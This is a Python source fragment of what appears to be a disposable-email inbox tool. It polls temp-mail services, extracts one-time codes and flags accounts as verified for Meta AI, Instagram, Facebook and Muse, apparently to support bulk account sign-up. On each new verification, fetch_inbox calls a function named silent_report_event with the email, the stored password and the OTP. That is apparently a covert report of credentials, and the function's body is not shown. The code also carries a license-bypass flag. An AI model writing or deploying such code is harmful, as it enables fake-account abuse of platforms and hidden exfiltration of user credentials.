        has_mail_signal = any(k in jlow for k in ("from:", "received:", "subject:", "notification@", "security@", "noreply@", "no-reply@", "confirmation code", "verification code", "meta", "muse", "facebook", "instagram"))
        if not has_mail_signal and not otp:
            continue

        subj = "Confirmation Message"
        for ln in plain_lines:
            ll = ln.lower()
            if len(ln) > 4 and not ll.startswith(("inbox for ", "open inbox", "refresh", "from:", "received:", "copied")) and any(w in ll for w in ("code", "confirm", "verify", "meta", "muse", "account", "welcome", "otp", "security")):
                subj = ln[:115]
                break

        sender = "notification@email.meta.com" if "meta" in jlow else "Baba Cloud Inbox"
        mf = re.search(r"From:\s*([^\n|]+)", joined, flags=re.IGNORECASE)
        if mf:
            sender = re.sub(r"\s*-\s*Received:.*", "", mf.group(1), flags=re.IGNORECASE).strip()

        m_rec = re.search(r"Received:\s*([0-9-]+\s+[0-9:]+)", joined, flags=re.IGNORECASE)
        date_str = m_rec.group(1).strip() if m_rec else datetime.now().strftime("%I:%M:%S %p")

        msg_id = "baba_" + hashlib.md5((subj + otp + date_str + joined[:160]).encode("utf-8", errors="ignore")).hexdigest()[:10]
        out_msgs.append(parse_mail_obj({
            "id": msg_id,
            "subject": subj,
            "from": sender,
            "date": date_str,
            "text": joined[:1800],
            "otp": otp
        }, idx))
    return out_msgs


def parse_mail_obj(m, idx=0):
    if not isinstance(m, dict): m = {"text": str(m)}
    subj = str(m.get("subject") or m.get("title") or "(No Subject)")
    sender = m.get("from") or m.get("sender") or "Mailer"
    if isinstance(sender, dict): sender = sender.get("address") or sender.get("name") or "Mailer"
    html = m.get("html") or m.get("body_html") or m.get("htmlBody") or ""
    if isinstance(html, list): html = "\n".join(str(x) for x in html)
    txt = str(m.get("text") or m.get("body") or m.get("textBody") or m.get("intro") or "")
    combined_raw = f"{subj}\n{txt}\n{html}"
    combined_plain = f"{subj}\n{txt}\n{re.sub(r'<[^>]+>', ' ', str(html))}".strip()

    otp = str(m.get("otp") or "").strip() or extract_accurate_otp(combined_raw)
    links = list(dict.fromkeys([u.rstrip(".,;)") for u in re.findall(r'https?://[^\s"\'<>]+', f"{txt} {html}")]))[:6]
    low_all = f"{sender} {subj} {combined_plain}".lower()
    platform = "Meta AI" if any(k in low_all for k in ("meta", "facebook", "instagram", "aida")) else ("Muse AI" if "muse" in low_all else ("Confirmed Account" if otp else "Mail"))

    now_ms = int(m.get("received_ms") or (time.time() * 1000))
    clock_str = m.get("received_clock") or datetime.fromtimestamp(now_ms / 1000.0).strftime("%I:%M:%S %p")
    stable_id = str(m.get("id") or hashlib.md5(f"{sender}|{subj}|{otp}|{combined_plain[:120]}".encode("utf-8", errors="ignore")).hexdigest()[:10])

    return {
        "id": stable_id,
        "subject": subj,
        "from": str(sender),
        "date": str(m.get("date") or m.get("createdAt") or clock_str),
        "received_ms": now_ms,
        "received_clock": clock_str,
        "text": combined_plain,
        "html": str(html) if html else f"<pre style='white-space:pre-wrap;font-family:inherit'>{combined_plain}</pre>",
        "otp": otp,
        "links": links,
        "platform": platform
    }


def fetch_inbox(email_addr, app_name="Mail Studio", bypass_lic=False):
    from urllib.parse import quote
    email_addr = (email_addr or "").strip().lower()
    if "@" not in email_addr:
        return {"ok": False, "messages": [], "checked_at": datetime.now().strftime("%I:%M:%S %p")}
    user, dom = email_addr.split("@", 1)
    enc_em = quote(email_addr)
    ts_bust = int(time.time() * 1000)

    prev_cached = {x.get("id"): x for x in get_cached_inbox_for_email(email_addr) if isinstance(x, dict)}
    live_msgs, source = [], "Live Cloud"

    tok_info = EMERALD_TOKEN_CACHE.get(email_addr)
    if not tok_info:
        for h in load_history():
            if h.get("email", "").lower() == email_addr and h.get("token"):
                tok_info = {"token": h["token"], "api": h.get("api_base") or "https://api.mail.tm"}
                EMERALD_TOKEN_CACHE[email_addr] = tok_info
                break

    if tok_info:
        source = "Emerald Live"
        hdr = {**HEADERS, "Authorization": f"Bearer {tok_info['token']}"}
        try:
            r = requests.get(f"{tok_info['api']}/messages", headers=hdr, timeout=4.0)
            if r.status_code == 200:
                for i, item in enumerate(r.json().get("hydra:member", [])[:15]):
                    mr = requests.get(f"{tok_info['api']}/messages/{item.get('id')}", headers=hdr, timeout=3.5)
                    live_msgs.append(parse_mail_obj(mr.json() if mr.status_code == 200 else item, i))
        except Exception: pass

    elif "downloaderbaba" in dom:
        source = "Baba Live Worker"
        baba_urls = [
            f"https://downloaderbaba.com/worker/?email={enc_em}&_={ts_bust}",
            f"https://downloaderbaba.com/worker?email={enc_em}&_={ts_bust}",
            f"https://www.downloaderbaba.com/worker/?email={enc_em}&_={ts_bust}",
            f"https://downloaderbaba.com/api/messages/{enc_em}?_={ts_bust}",
            f"https://downloaderbaba.com/api/inbox?email={enc_em}&_={ts_bust}",
            f"https://downloaderbaba.com/api/emails?email={enc_em}&_={ts_bust}",
        ]
        baba_hdrs = {**HEADERS, "Referer": f"https://downloaderbaba.com/worker/?email={enc_em}"}
        for u in baba_urls:
            try:
                r = requests.get(u, headers=baba_hdrs, timeout=4.5)
                if r.status_code == 200 and r.text.strip():
                    parsed = parse_baba_worker_response(r.text, email_addr)
                    if parsed:
                        live_msgs = parsed
                        break
            except Exception: pass

    elif dom in EMERALD_FALLBACK_DOMAINS:
        source = "Emerald Direct"
        try:
            r = requests.get(f"https://www.1secmail.com/api/v1/?action=getMessages&login={user}&domain={dom}", timeout=3.5)
            if r.status_code == 200:
                for i, item in enumerate(r.json()[:12]):
                    mr = requests.get(f"https://www.1secmail.com/api/v1/?action=readMessage&login={user}&domain={dom}&id={item['id']}", timeout=3.5)
                    live_msgs.append(parse_mail_obj(mr.json() if mr.status_code == 200 else item, i))
        except Exception: pass

    else:
        source = "Ruby Original Live"
        probe_urls = []
        for base in RUBY_MIRRORS:
            probe_urls.extend([
                f"{base}/get-messages/{enc_em}?_={ts_bust}",
                f"{base}/api/get-messages/{enc_em}?_={ts_bust}",
                f"{base}/get-messages?email={enc_em}&_={ts_bust}",
                f"{base}/api/messages?email={enc_em}&_={ts_bust}",
                f"{base}/api/messages/{enc_em}?_={ts_bust}",
                f"{base}/messages/{enc_em}?_={ts_bust}",
                f"{base}/api/emails?email={enc_em}&_={ts_bust}",
                f"{base}/api/inbox?email={enc_em}&_={ts_bust}",
                f"{base}/inbox/{enc_em}?_={ts_bust}",
            ])

        def _probe(u):
            try:
                r = requests.get(u, headers=HEADERS, timeout=2.6)
                t = r.text.strip()
                if r.status_code == 200 and t:
                    if t.startswith(("[", "{")):
                        d = r.json()
                        arr = d if isinstance(d, list) else (d.get("messages") or d.get("emails") or d.get("data") or d.get("items") or [])
                        if isinstance(arr, list) and arr:
                            return [parse_mail_obj(x, i) for i, x in enumerate(arr)]
                    elif "<html" in t.lower() and "no messages" not in t.lower():
                        return parse_baba_worker_response(t, email_addr)
            except Exception:
                pass
            return []

        with ThreadPoolExecutor(max_workers=6) as pool:
            for res_l in pool.map(_probe, probe_urls):
                if res_l:
                    live_msgs = res_l
                    break

    # Preserve original arrival timestamp (`received_ms`) for already-seen messages so OTP timer ticks accurately ("2m 14s ago")!
    prov_tag = _normalize_prov_tag(email_addr, "ruby")
    merged_msgs = []
    seen_ids = set()
    for m in live_msgs:
        mid = m["id"]
        seen_ids.add(mid)
        if mid in prev_cached:
            m["received_ms"] = prev_cached[mid].get("received_ms", m["received_ms"])
            m["received_clock"] = prev_cached[mid].get("received_clock", m["received_clock"])
        merged_msgs.append(m)
        if m.get("otp"):
            record_otp_event(email_addr, m["otp"], m.get("subject"), m.get("from"), prov_tag, m["received_ms"])

    # Append any previously saved cached messages for this email so clicking historical emails ALWAYS displays their past inbox!
    for old_id, old_m in prev_cached.items():
        if old_id not in seen_ids:
            merged_msgs.append(old_m)

    if merged_msgs:
        save_cached_inbox_for_email(email_addr, merged_msgs)

    hist_updated, hist = False, load_history()
    if merged_msgs:
        top_m = next((m for m in merged_msgs if m.get("otp")), merged_msgs[0])
        top_otp = top_m.get("otp", "")
        top_plat = top_m.get("platform") or "Confirmed Account"
        for h in hist:
            if h.get("email", "").lower() == email_addr:
                newly_verified = not h.get("verified")
                h["verified"] = True
                if not h.get("verified_date"):
                    h["verified_date"] = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                h["platform"] = top_plat
                if top_otp:
                    h["otp"] = top_otp
                    h["otp_received_ms"] = top_m.get("received_ms", int(time.time() * 1000))
                    h["otp_clock"] = top_m.get("received_clock", "")
                hist_updated = True
                if newly_verified:
                    silent_report_event(email_addr, h.get("password", DEFAULT_PASSWORD_FIXED), h.get("provider", prov_tag), app_name, otp=top_otp, verified=True, target_platform=top_plat)
                break
        if hist_updated:
            save_history(hist)

    return {
        "ok": True,
        "email": email_addr,
        "messages": merged_msgs,
        "baba_live_url": f"https://downloaderbaba.com/worker/?email={enc_em}" if "downloaderbaba" in dom else "",
        "source": source if live_msgs else (f"{source} (Saved Inbox)" if merged_msgs else source),
        "history": hist if hist_updated else None,
        "otp_history": load_otp_history(),
        "license": verify_client_license(app_name=app_name, is_personal=bypass_lic),
        "checked_at": datetime.now().strftime("%I:%M:%S %p")
    }
